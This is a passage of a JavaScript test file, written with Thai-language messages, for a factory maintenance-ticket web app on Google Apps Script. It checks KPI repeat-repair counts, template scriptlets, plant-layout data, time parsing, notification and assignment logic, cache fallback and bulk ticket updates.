    assert.ok(/\$\("#kwBody"\)\?\.addEventListener\("change", \(e\) => \{ if \(e\.target\.matches\("textarea"\)\) saveKpiWhy\(e\.target\); \}\)/.test(app4), "บันทึกตอนแก้เสร็จ");
    assert.ok(/kpiBuildXlsx\(window\.JSZip, tpl\.b64, rows, year, notes, report\)/.test(app4) && /const upTo = kpiUpTo\(year, sel\)/.test(app4), "ส่งออกเอาหมายเหตุไปใส่ฟอร์ม · ใช้ช่วงเดือนเดียวกับหน้าจอ");
    assert.ok(/ตกเป้าแต่หมายเหตุยังไม่ครบ/.test(app4), "เตือนตอนส่งออกถ้ามีเดือนที่ตกแต่หมายเหตุไม่ครบ");
    ["kwModal", "kwTitle", "kwSub", "kwBody", "kwClose"].forEach((id) => assert.strictEqual(idx4.split('id="' + id + '"').length, 2, id));
    [["repeat", "k.repeatRate <= 10"], ["open", "!k.open"], ["pm", "k.pmRate === 100"], ["breakdown", "k.breakdownRate <= 3"]].forEach(([key, cond]) =>
      assert.ok(app4.includes("judge(" + cond + ")") && app4.includes('kw: kwBtn("' + key + '", KW.' + key + ")"), "การ์ด " + key + " ต้องมีปุ่มระบุสาเหตุ"));
    assert.ok(/const w = e\.target\.closest\("\[data-kw-open\]"\);\s*if \(w\) \{ e\.stopPropagation\(\); openKwModal\(w\.dataset\.kwOpen\); return; \}[\s\S]{0,200}const d = e\.target\.closest\("\[data-drill\]"\)/.test(app4), "กดปุ่มต้องไม่ทะลุไปเปิดรายละเอียดของการ์ด");
    assert.ok(/const KW = kpiOnly && isUnlocked\(\) \? kwCardState\(p\) : \{\}/.test(app4), "ปุ่มขึ้นเฉพาะเมนู KPI ตอนล็อกอินแล้ว");
  }
}

// ซ่อมซ้ำ "เหตุเดิม" (แบบกลาง): เครื่องเดิม + รหัสสาเหตุเดียวกัน ภายใน N วัน — ตัวเลขเสริม ไม่แทนตัวที่ตรงกับไฟล์ KPI Report
{
  const T = (id, machine, day, cause, o) => Object.assign({ ticket_id: id, machine_name: machine, created_at: "2026-09-" + day + "T08:00:00Z", cause_code: cause, status: STATUS.DONE, description: "อาการ " + id }, o || {});
  const list = [
    T("A1", "XPE 2", "01", "ลูกปืน"), T("A2", "XPE 2", "10", "มอเตอร์"),        // เครื่องเดิมแต่คนละเหตุ → ไม่นับเป็นเหตุเดิม (แต่นับเป็นซ่อมซ้ำตามเครื่อง)
    T("A3", "XPE 2", "20", "ลูกปืน"),                                           // เหตุเดิมกับ A1 ห่าง 19 วัน แม้มี A2 คั่นกลาง → นับ
    T("B1", "UV 1", "05", "ลูกปืน"), T("B2", "UV 1", "08", ""),                // ใบไม่มีรหัสสาเหตุ ประเมินไม่ได้ → ไม่นับ
    T("C1", "Cut Slot2", "01", "สายพาน"), T("C2", "Cut Slot2", "28", "สายพาน"),   // ห่าง 27 วัน (ในกรอบ 30)
    T("D1", "Hot mix 3", "01", "สายพาน"), T("D2", "XPE 2", "02", "สายพาน"),      // คนละเครื่อง → ไม่นับ
    T("E1", "Extrusion 3", "01", "ซีล"), T("E2", "Extrusion 3", "30", "ซีล", { created_at: "2026-10-05T08:00:00Z" }),   // ห่าง 34 วัน เกินกรอบ
    { ticket_id: "F1", machine_name: "", created_at: "2026-09-01T08:00:00Z", cause_code: "ซีล" }, { ticket_id: "F2", machine_name: "", created_at: "2026-09-02T08:00:00Z", cause_code: "ซีล" },   // งานอาคารไม่มีเครื่อง
  ];
  const r = Array.from(findRepeatsCause(list, 30));
  assert.deepStrictEqual(r.map((x) => x.prev.ticket_id + ">" + x.curr.ticket_id + ":" + x.cause).sort(), ["A1>A3:ลูกปืน", "C1>C2:สายพาน"], "นับเฉพาะเครื่องเดิม + รหัสสาเหตุเดียวกัน (ข้ามใบที่คั่นกลางได้) ในกรอบ 30 วัน");
  assert.strictEqual(r.find((x) => x.curr.ticket_id === "A3").gapDays, 19);
  assert.ok(r.every((x) => x.machine && x.cost === 0 && x.cost !== undefined));
  assert.strictEqual(findRepeatsCause(list, 10).length, 0, "กรอบแคบลง = ไม่เข้าเกณฑ์");
  assert.strictEqual(findRepeatsCause(list, 40).length, 3, "กรอบกว้างขึ้นจับ E1>E2 ด้วย");
  assert.strictEqual(findRepeatsCause([], 30).length, 0);
  assert.strictEqual(findRepeats(list, 30).filter((x) => x.machine === "XPE 2").length, 3, "ตัวเลขเดิม (ตามเครื่อง) ไม่เปลี่ยน — ยังนับ A1>A2, A2>A3, A3>D2");

  const k = kpiSummary(list.filter((t) => t.machine_name), 72, {}, 30, null);
  assert.strictEqual(k.repeatCauseCases, 2, "เคสเหตุเดิม = ใบซ้ำที่ไม่ซ้ำกัน");
  assert.strictEqual(k.repeatCauseRate, Math.round(2 / 11 * 100), "ตัวหารเดียวกับ % ซ่อมซ้ำหลัก (ใบทั้งหมด) เทียบกันได้");
  assert.ok(k.repeatCauseRate <= k.repeatRate, "เหตุเดิมซ้ำเป็นสับเซตของซ่อมซ้ำตามเครื่อง: " + k.repeatCauseRate + " vs " + k.repeatRate);
  assert.strictEqual(k.causeCoded, 10); assert.strictEqual(k.causeCodedRate, 91, "บอกสัดส่วนใบที่มีรหัสสาเหตุ — ตัวเลขนี้เชื่อได้แค่ไหนขึ้นกับตัวนี้");
  const d = kpiDrill("repeatCause", k, { list: list.filter((t) => t.machine_name) }, 72);
  assert.deepStrictEqual(Array.from(d.rows.map((x) => x.id)).sort(), ["A3", "C2"], "รายละเอียดกดเปิดใบซ้ำได้");
  assert.ok(/เหตุเดิม/.test(d.title) && /2 เคส/.test(d.formula) && Array.from(d.head).includes("รหัสสาเหตุ"));
  assert.ok(KPI_PICK.some((x) => x[0] === "repeatCause"), "เลือกดูทีละตัวได้");
  assert.strictEqual(kpiSummary([], 72, {}, 30, null).repeatCauseRate, 0);
  const src5 = fs.readFileSync("gas/app.html", "utf8"), idx5 = fs.readFileSync("gas/index.html", "utf8");
  assert.ok(/เหตุเดิมซ้ำ/.test(src5.slice(src5.indexOf('card({ label: "% ซ่อมซ้ำ"'), src5.indexOf('card({ label: "% ซ่อมซ้ำ"') + 1400)), "การ์ด KPI ซ่อมซ้ำมีบรรทัดเหตุเดิมซ้ำ");
  assert.ok(/<th class="th">รหัสสาเหตุ<\/th>/.test(idx5.slice(idx5.indexOf('id="repeatBody"') - 600, idx5.indexOf('id="repeatBody"'))), "ตารางคู่ใบซ้ำมีคอลัมน์รหัสสาเหตุ");
  assert.ok(/KPI Report/.test(src5) && !/repeatCauseCases/.test(src5.slice(src5.indexOf("function kpiMonthRows"), src5.indexOf("function kpiReportEdits"))), "ไฟล์ KPI Report ส่ง DCC ยังใช้นิยามเดิมตามไฟล์ ไม่ปนตัวเลขเสริม");
}

// GAS คอมไพล์ทุก <? ?> ใน index.html ไม่เว้นแม้อยู่ใน HTML comment
// เคยพังมาแล้วเพราะเขียน <?= ?> ไว้ในคอมเมนต์ แล้วได้ SyntaxError ชี้ไปที่ Code.gs แทน
{
  const idx = fs.readFileSync("gas/index.html", "utf8");
  const tags = idx.match(/<\?[\s\S]*?\?>/g) || [];
  const allowed = ['<?!= include("tw") ?>', '<?!= include("styles") ?>',
                   '<?= prefillMachine ?>', '<?= plantUrl ?>', '<?= systemName ?>', '<?= tvFlag ?>', '<?= tvKey ?>', '<?!= include("app") ?>', '<?!= include("guide") ?>', '<?!= include("festival") ?>', '<?!= include("tour") ?>', '<?= festOn ?>', '<?= festForce ?>', '<?= keepDays ?>'];
  /* tw ต้องมา "หลัง" styles — ตัว CDN เดิมฉีด <style> เข้ามาทีหลังเสมอ ทั้งไฟล์เขียนบนสมมติฐานนั้น
     เคยสลับมาไว้ข้างหน้าแล้วพังทันที: .hidden กับ .tab-btn specificity เท่ากัน ลำดับเป็นตัวตัดสิน
     .tab-btn{display:flex} ชนะ เมนูที่ต้องซ่อนตอนไม่ล็อกอินโผล่หมด จุดแดงกระดิ่งค้างติด */
  assert.ok(idx.indexOf('include("styles")') < idx.indexOf('include("tw")'),
    'include("tw") ต้องอยู่หลัง include("styles")');
  tags.forEach((t) => {
    assert.ok(allowed.includes(t),
      "scriptlet แปลกปลอมใน index.html: " + t + " — ห้ามเขียน <? ?> แม้ในคอมเมนต์");
    assert.ok(!/;\s*\?>$/.test(t),
      "scriptlet ต้องเป็น expression ล้วน ห้ามมี ; ปิดท้าย: " + t);
  });
}

// ผังโรงงาน: เอนจิน (plant.html) กับข้อมูลผัง (plant_layout.html) แยกไฟล์กัน
// โรงงานอื่นแก้แต่ไฟล์ข้อมูล — ตรวจให้ว่าแก้แล้วยังสอดคล้องกันเอง ก่อนจะกด deploy แล้วหน้าผังพัง
{
  const pl = fs.readFileSync("gas/plant.html", "utf8");
  assert.deepStrictEqual(pl.match(/<\?[\s\S]*?\?>/g), ['<?!= include("plant_layout") ?>'],
    "plant.html ต้องมี scriptlet เดียวคือ include ไฟล์ข้อมูลผัง");

  const lay = fs.readFileSync("gas/plant_layout.html", "utf8");
  const L = new Function(lay + "\nreturn { BLD_W, BLD_H, WALLS, LAYOUT, ROOMS, STORES, ZONEBOX, YARDS, STAGES };")();
  assert.ok(L.BLD_W > 0 && L.BLD_H > 0, "BLD_W/BLD_H ต้องเป็นเมตรที่มากกว่าศูนย์");
  const finite = (...v) => v.every((n) => typeof n === "number" && isFinite(n));
  L.WALLS.forEach((w) => assert.ok(w.length === 4 && finite(...w), "WALLS ต้องเป็น [x1,y1,x2,y2]: " + w));

  const ids = L.LAYOUT.map((m) => m.id), names = L.LAYOUT.map((m) => m.n);
  assert.strictEqual(new Set(ids).size, ids.length, "id เครื่องในผังซ้ำกัน");
  assert.strictEqual(new Set(names).size, names.length, "ชื่อเครื่องในผังซ้ำกัน — ทะเบียนหนึ่งแถวจับคู่ได้ตำแหน่งเดียว");
  L.LAYOUT.forEach((m) => {
    assert.ok(m.id && m.n && m.k && finite(m.x, m.y), "เครื่องในผังต้องมี id n k x y: " + JSON.stringify(m));
  });
  L.STAGES.forEach((st) => {
    st.ids.forEach((i) => assert.ok(ids.includes(i), "ขั้นตอน " + st.id + " อ้างเครื่องที่ไม่มีในผัง: " + i));
    assert.ok(st.at.length === 2 && finite(...st.at), "ขั้นตอน " + st.id + " ต้องมีจุด at [x,y]");
  });
  [L.ROOMS, L.STORES, L.ZONEBOX, L.YARDS].forEach((arr) =>
    arr.forEach((r) => assert.ok(r.t && finite(r.x0, r.y0, r.x1, r.y1) && r.x1 > r.x0 && r.y1 > r.y0,
      "กรอบต้องมี t และ x0<x1 y0<y1: " + JSON.stringify(r))));
}

// Code.gs: รันทั้งไฟล์ในกล่องเปล่า ได้ตรวจ syntax ไปในตัว แล้วทดสอบ legacyEnd_
// ของเดิมเก็บเวลาซ่อมจบเป็นเวลานาฬิกาล้วน ถ้าแปลงผิดสถิติเวลาซ่อมเพี้ยนทั้งระบบ
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  const { legacyEnd_ } = gas;
  const start = new Date(2026, 0, 5, 8, 0);

  const sameDay = legacyEnd_(start, new Date(1899, 11, 30, 15, 30));
  assert.strictEqual(sameDay.getFullYear(), 2026, "เวลานาฬิกาล้วนต้องได้ปีของใบแจ้ง ไม่ใช่ 1899");
  assert.strictEqual(sameDay.getDate(), 5);
  assert.strictEqual(sameDay.getHours(), 15);

  const asText = legacyEnd_(start, "17:41");
  assert.strictEqual(asText.getHours(), 17, "บางแถวเก็บเวลามาเป็นข้อความ");
  assert.strictEqual(asText.getMinutes(), 41);

  const overnight = legacyEnd_(new Date(2026, 0, 5, 22, 0), "01:30");
  assert.strictEqual(overnight.getDate(), 6, "ซ่อมจบก่อนเวลาแจ้ง = ข้ามเที่ยงคืน ต้องบวกวัน");

  const full = legacyEnd_(start, new Date(2026, 0, 7, 9, 0));
  assert.strictEqual(full.getDate(), 7, "แถวที่เก็บวันเวลาเต็มมาแล้วต้องใช้ตามนั้น");

  ["", null, "ไม่ระบุ"].forEach((v) =>
    assert.strictEqual(legacyEnd_(start, v), "", "ค่าที่อ่านไม่ออกต้องเว้นว่าง ไม่ใช่ Invalid Date"));
}

/* ═══ ตัวกรองช่วงวันที่ ═══ */
// ต้องอิงเวลาเครื่อง ไม่ใช่ UTC — ใบที่แจ้ง 06:00 เช้าในไทย ถ้าใช้ toISOString() จะกลายเป็นเมื่อวาน
const early = new Date(2026, 8, 19, 6, 0);
assert.strictEqual(ymd(early), "2026-09-19", "ใบเช้ามืดต้องอยู่ในวันที่แจ้งจริง");
assert.strictEqual(ymd(new Date(2026, 8, 19, 23, 59)), "2026-09-19");
assert.strictEqual(ymd(new Date(2026, 0, 5)), "2026-01-05", "เดือนและวันต้องเติมศูนย์หน้า");
assert.strictEqual(ymd(""), "", "ค่าว่างต้องได้ค่าว่าง ไม่ใช่ NaN");
// เทียบเป็นข้อความได้เพราะรูปแบบ YYYY-MM-DD เรียงตรงกับลำดับเวลา
assert.ok(ymd(new Date(2026, 8, 19)) >= "2026-09-01" && ymd(new Date(2026, 8, 19)) <= "2026-09-30");

/* ═══ ข้อความสำหรับไลน์ ═══ */
const lt = lineText({ ticket_id: "MT-0316/2569", machine_name: "Wpc crusher", priority: "ด่วน",
                      description: "มีเสียงดังผิดปกติ", reporter: "สมชาย", department: "ฝ่ายผลิต",
                      created_at: "2026-09-04T01:42:00.000Z", status: "รอซ่อม", assignee: "" });
assert.ok(lt.includes("MT-0316/2569") && lt.includes("[ด่วน]"), "ต้องมีเลขที่และความสำคัญ");
assert.ok(lt.includes("Wpc crusher") && lt.includes("มีเสียงดังผิดปกติ"));
assert.ok(lt.includes("สมชาย (ฝ่ายผลิต)"), "ผู้แจ้งต้องมีฝ่ายกำกับ");
assert.ok(lt.includes("ยังไม่มอบหมาย"), "ยังไม่จ่ายงานต้องบอกชัด ไม่ใช่เว้นว่าง");
assert.ok(lt.includes("https://example.test/exec"), "ต้องแนบลิงก์เปิดใบงาน");
assert.ok(!lt.includes("สาเหตุ:"), "ช่องที่ยังไม่กรอกต้องไม่โผล่เป็นบรรทัดว่าง");

/* ═══ อาการว่าง ต้องตกกลับไปแสดงสาเหตุ ═══ */
// ใบเก่า 95% กรอกอาการไว้ในช่องสาเหตุ ถ้าไม่ตกกลับ หน้ารายการจะว่างเปล่า
assert.strictEqual(symptom({ description: "มอเตอร์ไหม้", cause: "ลูกปืนแตก" }), "มอเตอร์ไหม้");
assert.strictEqual(symptom({ description: "", cause: "ลูกปืนแตก" }), "ลูกปืนแตก");
assert.strictEqual(symptom({ description: "", cause: "" }), "");
assert.strictEqual(symptom({}), "");

/* ═══ บังคับเลือกเครื่องจักรเฉพาะงานที่เป็นเครื่องจักร ═══ */
// กฎนี้ต้องตรงกับ needsMachine_ ใน Code.gs เป๊ะ ๆ ถ้าหลุดจากกันฝั่งใดฝั่งหนึ่งจะปฏิเสธใบผิด
["เครื่องจักร", "PM เครื่องจักร"].forEach((w) =>
  assert.ok(needsMachine(w), w + " ต้องบังคับเลือกเครื่องจักร"));
["งานโครงสร้างอาคารและสถานที่", "อุปกรณ์สำนักงาน", "งานสร้างใหม่", "ซ่อมบำรุงอาคาร", "", undefined]
  .forEach((w) => assert.ok(!needsMachine(w), String(w) + " ไม่ควรบังคับ"));

// งานที่ไม่มีเครื่องจักรต้องไม่โผล่เป็นแท่งไร้ชื่อในกราฟอันดับเครื่องจักร
const mixed = [...data, mk("C1", "", "2026-04-01T08:00:00Z", { cost: 900 })];
assert.ok(!machineStats(mixed).some((m) => !m.machine), "ต้องไม่มีรายการชื่อว่างในสถิติรายเครื่อง");

/* ═══ ตัวอ่านพารามิเตอร์จากโปรเจคอื่น ═══ */
// อ่านชีตที่เราไม่ได้ออกแบบเอง จึงต้องเดาหัวคอลัมน์ให้ถูกทั้งทรง long และ wide
// เดาพลาด = หน้าเว็บว่างเปล่าโดยไม่มีใครรู้ว่าทำไม
{
  const makeSheet = (name, values) => ({
    getName: () => name,
    getLastRow: () => values.length,
    getLastColumn: () => (values[0] || []).length,
    getDataRange: () => ({ getValues: () => values.map((r) => r.slice()) }),
    getRange: (r, c, nr, nc) => ({ getValues: () => [values[r - 1].slice(c - 1, c - 1 + nc)] }),
  });

  const run = (sheets, machine) => {
    const gas = {};
    vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
    gas.PropertiesService = {
      getScriptProperties: () => ({ getProperty: (k) => (k === "PARAM_SHEET_ID" ? "FAKE" : "") }),
    };
    gas.SpreadsheetApp = { openById: () => ({ getName: () => "ไฟล์พารามิเตอร์", getSheets: () => sheets }) };
    gas.Session = { getScriptTimeZone: () => "Asia/Bangkok" };
    gas.Utilities = {
      formatDate: (d) => `${d.getFullYear()}-${String(d.getMonth() + 1).padStart(2, "0")}` +
                         `-${String(d.getDate()).padStart(2, "0")}`,
    };
    gas.cfg_ = () => "";                      // ไม่ตั้งค่าทับ = ต้องเดาเอาเองให้ได้
    gas.requireAuth_ = () => ({ name: "ช่างชล", role: "LEAD" });
    gas.canonical_ = (x) => String(x || "").trim();
    return gas.apiParamData("t", machine, "", "");
  };

  const d1 = new Date(2026, 8, 20, 8, 0), d2 = new Date(2026, 8, 21, 8, 0);
  const spec = makeSheet("พิกัดพารามิเตอร์", [
    ["เครื่องจักร", "พารามิเตอร์", "หน่วย", "ค่าต่ำสุด", "ค่ามาตรฐาน", "ค่าสูงสุด"],
    ["Ext3", "อุณหภูมิ", "°C", 165, 175, 185],
  ]);

  // ทรง long — แถวละหนึ่งค่า
  const long = run([spec, makeSheet("บันทึกพารามิเตอร์", [
    ["ประทับเวลา", "วันที่", "กะ", "เครื่องจักร", "พารามิเตอร์", "ค่า", "ผู้บันทึก"],
    ["", d1, "กะเช้า", "Ext3", "อุณหภูมิ", 170, "ชล"],
    ["", d2, "กะเช้า", "Ext3", "อุณหภูมิ", 191, "ชล"],
  ])], "Ext3");
  assert.strictEqual(long.layout, "long");
  assert.strictEqual(long.rows.length, 2);
  assert.strictEqual(long.rows[0].status, "ปกติ");
  assert.strictEqual(long.rows[1].status, "สูงกว่าพิกัด", "เกินค่าสูงสุดต้องถูกจับได้");
  assert.strictEqual(long.rows[0].unit, "°C", "หน่วยต้องดึงมาจากตารางพิกัด");

  // ทรง wide — แถวละหนึ่งกะ คอลัมน์ที่เหลือคือพารามิเตอร์ (ทรงของ Google Form)
  const wide = run([makeSheet("Form Responses 1", [
    ["ประทับเวลา", "เครื่องจักร", "กะ", "อุณหภูมิ", "ความเร็วสกรู", "ผู้บันทึก"],
    [d1, "Ext3", "กะเช้า", 170, 16, "ชล"],
    [d2, "Ext3", "กะบ่าย", 191, "", "ชล"],
  ])], "Ext3");
  assert.strictEqual(wide.layout, "wide");
  assert.strictEqual(wide.rows.length, 3, "ช่องว่างคือไม่ได้วัด ต้องไม่กลายเป็น 0");
  assert.ok(wide.rows.every((r) => r.value !== 0));
  assert.strictEqual(wide.machines.join(), "Ext3");

  // บันทึกซ้ำกะเดิม = แก้ค่า เก็บแถวท้ายสุด ไม่ใช่สองจุดซ้อนกันบนกราฟ
  const dup = run([makeSheet("param", [
    ["วันที่", "กะ", "เครื่องจักร", "พารามิเตอร์", "ค่า"],
    [d1, "กะเช้า", "Ext3", "อุณหภูมิ", 170],
    [d1, "กะเช้า", "Ext3", "อุณหภูมิ", 178],
  ])], "");
  assert.strictEqual(dup.rows.length, 1);
  assert.strictEqual(dup.rows[0].value, 178, "ค่าที่แก้ทีหลังต้องชนะ");

  // ไม่มีคอลัมน์เครื่องจักร = บอกให้ไปตั้งค่า ไม่ใช่เงียบแล้วโชว์ตารางว่าง
  assert.throws(() => run([makeSheet("x", [["วันที่", "ค่า"], [d1, 1]])], ""),
    /ตั้งค่า/, "หาคอลัมน์เครื่องจักรไม่เจอต้อง error ที่อ่านรู้เรื่อง");
}

/* ═══ มอบหมายงานได้หลายคน ═══ */
// เก็บหลายชื่อไว้ในช่องเดียวคั่นด้วยจุลภาค เทียบด้วย indexOf บนสตริงดิบไม่ได้เด็ดขาด
// "ชล" กับ "ช่างชล" เป็นคนละคน แต่ชื่อหนึ่งเป็นสับสตริงของอีกชื่อ
assert.strictEqual(nameList("ช่างชล, ช่างตั้ม ,ชล").join("|"), "ช่างชล|ช่างตั้ม|ชล");
assert.strictEqual(nameList("").length, 0);
assert.strictEqual(nameList(null).length, 0);
assert.strictEqual(nameList("ช่างชล,,  ,ช่างตั้ม").join("|"), "ช่างชล|ช่างตั้ม", "ช่องว่างกลางต้องถูกทิ้ง");

assert.ok(!hasName("ช่างชล", "ชล"), "ชื่อที่เป็นสับสตริงของอีกชื่อ ห้ามแมตช์กัน");
assert.ok(hasName("ช่างชล", "ช่างชล"));
assert.ok(hasName("ช่างตั้ม, ช่างเบิร์ด, ชล", "ชล"), "ชื่อสั้นที่อยู่ในรายการจริงต้องแมตช์");
assert.ok(!hasName("ช่างตั้ม, ช่างเบิร์ด", "ช่างชล"));
assert.ok(!hasName("", "ช่างชล"));
assert.ok(!hasName(undefined, "ช่างชล"));

// กฎเดียวกันต้องอยู่ฝั่ง server ด้วย ไม่งั้นอีเมลแจ้งมอบหมายจะส่งผิดคน
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  assert.strictEqual(gas.nameList_("ช่างชล, ชล").join("|"), "ช่างชล|ชล");
  assert.strictEqual(gas.nameList_("").length, 0);
  assert.strictEqual(gas.nameList_(null).length, 0);
}

/* ═══ แคชข้ามคำขอ ═══ */
// แคชล่มต้องไม่ทำให้ระบบล่มตาม — ต้องตกกลับไปอ่านชีตเงียบ ๆ
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  gas.Logger = { log: () => {} };

  const store = {};
  gas.CacheService = { getScriptCache: () => ({
    get: (k) => (k in store ? store[k] : null),
    put: (k, v) => { store[k] = v; },
    removeAll: (ks) => ks.forEach((k) => delete store[k]),
  }) };

  gas.cachePut_("k", { a: 1, ไทย: "ได้" });
  assert.deepStrictEqual(gas.cacheGet_("k").a, 1);
  assert.strictEqual(gas.cacheGet_("k")["ไทย"], "ได้", "ภาษาไทยต้องผ่าน JSON ได้");
  assert.strictEqual(gas.cacheGet_("ไม่มีคีย์นี้"), null);

  /* ก้อนใหญ่เกินเพดานต้องถูกข้าม ไม่ใช่โยน error
     เพดานของ CacheService คิดเป็นไบต์ ภาษาไทยกินตัวละ 3 ไบต์
     เคยเช็คด้วย .length แล้วประเมินต่ำไป 3 เท่า — เทสต์นี้กันไม่ให้พลาดซ้ำ */
  gas.cachePut_("ok", { x: "ก".repeat(20000) });
  assert.ok(gas.cacheGet_("ok"), "20,000 ตัว = 60,000 ไบต์ ยังอยู่ในเพดาน");
  gas.cachePut_("big", { x: "ก".repeat(40000) });
  assert.strictEqual(gas.cacheGet_("big"), null, "40,000 ตัว = 120,000 ไบต์ ต้องถูกข้าม");

  // CacheService พังทั้งตัว
  gas.CacheService = { getScriptCache: () => { throw new Error("cache down"); } };
  assert.strictEqual(gas.cacheGet_("k"), null, "อ่านแคชพังต้องคืน null ไม่ใช่ throw");
  assert.doesNotThrow(() => gas.cachePut_("k", { a: 1 }), "เขียนแคชพังต้องไม่ throw");
  assert.doesNotThrow(() => gas.clearCache(), "ล้างแคชพังต้องไม่ throw");
}

/* ═══ ส่งซ่อมภายนอก: เลยกำหนดรับคืนหรือยัง ═══ */
{
  const day = (n) => new Date(Date.now() + n * 864e5).toISOString();
  assert.strictEqual(backLate({ status: STATUS.OUT, expect_back: day(-2) }), true, "เลยมา 2 วัน");
  assert.strictEqual(backLate({ status: STATUS.OUT, expect_back: day(2) }), false, "ยังไม่ถึงกำหนด");
  // นัดรับ "วันนี้" ตอนเช้า ยังไม่ถือว่าเลยกำหนด — เทียบที่ระดับวัน ไม่ใช่ timestamp
  assert.strictEqual(backLate({ status: STATUS.OUT, expect_back: day(0) }), false, "วันนี้ยังไม่เลย");
  assert.strictEqual(backLate({ status: STATUS.OUT, expect_back: "" }), false, "ไม่ได้ใส่กำหนดไว้");
  assert.strictEqual(backLate({ status: STATUS.REPAIR, expect_back: day(-9) }), false,
    "ของกลับมาแล้ว ไม่ต้องเตือนเรื่องรับคืนอีก");
}

/* ═══ กระดิ่งแจ้งเตือน ═══ */
{
  const yday = new Date(Date.now() - 864e5).toISOString();
  sandbox.setME({ name: "ช่างชล", role: "TECH" });
  sandbox.setTickets([
    { ticket_id: "T1", machine_name: "Cut Slot2", assignee: "ช่างชล", status: STATUS.WAIT },
    { ticket_id: "T2", machine_name: "Die Cut",   assignee: "ช่างเอ",  status: STATUS.WAIT },
    { ticket_id: "T3", machine_name: "Mixer",     assignee: "ช่างชล", status: STATUS.REPAIR,
      rejection_note: "ยังมีเสียงดัง", reject_count: 1 },
    { ticket_id: "T4", machine_name: "Press",     assignee: "ช่างชล", status: STATUS.REPAIR, due_at: yday },
    { ticket_id: "T5", machine_name: "Saw",       assignee: "ช่างชล", status: STATUS.DONE },
  ]);

  let keys = notifItems().map((x) => x.key);
  assert.ok(keys.includes("new:T1"), "งานใหม่ของตัวเองต้องเด้ง");
  assert.ok(!keys.some((k) => k.endsWith(":T2")), "งานของคนอื่นต้องไม่เด้ง");
  assert.ok(keys.includes("rej:T3:1"), "งานที่ถูกส่งกลับต้องเด้ง");
  assert.ok(keys.includes("late:T4:" + ymd(yday)), "งานเลยกำหนดต้องเด้ง");
  assert.ok(!keys.some((k) => k.endsWith(":T5")), "งานที่ปิดแล้วต้องไม่เด้ง");

  /* คีย์ต้องมีจำนวนครั้งที่ส่งกลับอยู่ด้วย ไม่งั้นคนที่กดอ่านรอบแรกแล้ว
     จะไม่มีทางรู้เลยว่าโดนส่งกลับรอบสอง */
  sandbox.setTickets([{ ticket_id: "T3", machine_name: "Mixer", assignee: "ช่างชล",
    status: STATUS.REPAIR, rejection_note: "ยังไม่หาย", reject_count: 2 }]);
  assert.ok(notifItems().map((x) => x.key).includes("rej:T3:2"), "ส่งกลับรอบสองต้องได้คีย์ใหม่");

  // ช่างธรรมดาไม่ต้องรับรู้ว่างานที่ไม่ใช่ของตัวเองยังไม่มีคนรับ นั่นเป็นงานของหัวหน้า
  sandbox.setTickets([{ ticket_id: "T9", machine_name: "Lathe", assignee: "", status: STATUS.WAIT }]);
  assert.strictEqual(notifItems().length, 0, "ช่างไม่เห็นงานที่ยังไม่มอบหมาย");
  sandbox.setME({ name: "หัวหน้าเอ", role: "LEAD" });
  assert.ok(notifItems().map((x) => x.key).includes("free:T9"), "หัวหน้าต้องเห็นงานที่ยังไม่จ่าย");

  sandbox.setME(null);
  assert.strictEqual(notifItems().length, 0, "ยังไม่ล็อกอิน = ไม่รู้ว่า \"ฉัน\" คือใคร");
  sandbox.setTickets([]);
}

/* ═══ จัดการงานทีละหลายใบ ═══ */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  gas.Logger = { log: () => {} };
  gas.requireAuth_ = () => ({ name: "หัวหน้าเอ", role: "LEAD" });

  let calls = [];
  gas.updateTicketInternal_ = (id, changes, ctx) => {
    if (id === "X9") throw new Error("ไม่พบใบแจ้งซ่อม X9");
    calls.push({ id, changes, ctx });
    return { ok: true };
  };

  let mails = [];
  gas.sendMail_ = (to, subj) => mails.push({ to, subj });
  gas.emailOf_ = (n) => n + "@test";
  gas.ticketLink_ = () => "";

  let r = gas.apiBulkUpdate("tok", ["A1", "A2", "A1"], { assignee: "ช่างชล" });
  assert.strictEqual(r.done, 2, "เลือกซ้ำต้องไม่กลายเป็นเขียนซ้ำ");
  assert.strictEqual(calls.length, 2);
  assert.strictEqual(calls[0].ctx.quiet, true, "ต้องปิดเมลรายใบ");
  assert.strictEqual(mails.length, 1, "จ่ายงาน 2 ใบให้คนเดียว ต้องส่งเมลฉบับเดียว");

  // ฟิลด์นอกรายการต้องถูกทิ้ง ไม่ใช่เขียนตามที่หน้าเว็บส่งมา
  calls = [];
  gas.apiBulkUpdate("tok", ["A1"], { status: "กำลังซ่อม", cost: 99999, verified_by: "ใครก็ไม่รู้" });
  assert.deepStrictEqual(Object.keys(calls[0].changes).join("|"), "status");

  // ปิดงานหลายใบพร้อมกันไม่ได้ — ISO ต้องมีผู้ตรวจรับเซ็นรายใบ
  assert.throws(() => gas.apiBulkUpdate("tok", ["A1"], { status: "ซ่อมเสร็จสมบูรณ์" }), /ตรวจรับ/);
  assert.throws(() => gas.apiBulkUpdate("tok", [], { status: "รอซ่อม" }), /ยังไม่ได้เลือกใบ/);
  assert.throws(() => gas.apiBulkUpdate("tok", ["A1"], { cost: 1 }), /ยังไม่ได้เลือกสิ่งที่จะแก้/);
  assert.throws(() => gas.apiBulkUpdate("tok", new Array(51).fill(0).map((_, i) => "T" + i),
    { status: "รอซ่อม" }), /ไม่เกิน 50/);

  // ใบที่พังต้องไม่ล้มทั้งชุด — ที่เหลือต้องไปต่อและรายงานกลับว่าใบไหนไม่ผ่าน
  calls = [];
  // เปลี่ยนความสำคัญ = server คิดกำหนดเสร็จใหม่ = เปลี่ยนกำหนด → ต้องมีเหตุผล (ตรวจก่อนเริ่มลูป ไม่แตะใบไหนเลย)
  assert.throws(() => gas.apiBulkUpdate("tok", ["A1", "A2"], { priority: "ด่วน" }), /ต้องระบุเหตุผลที่เปลี่ยนวันกำหนดเสร็จ/);
  assert.throws(() => gas.apiBulkUpdate("tok", ["A1"], { due_at: "2026-12-01T00:00:00Z", due_reason: "   " }), /ต้องระบุเหตุผล/);
  assert.strictEqual(calls.length, 0, "ปฏิเสธแล้วต้องไม่แตะใบไหนเลย");
  assert.throws(() => gas.apiBulkUpdate("tok", ["A1"], { priority: "ด่วน", due_reason: "ก".repeat(201) }), /ยาวเกิน 200/);
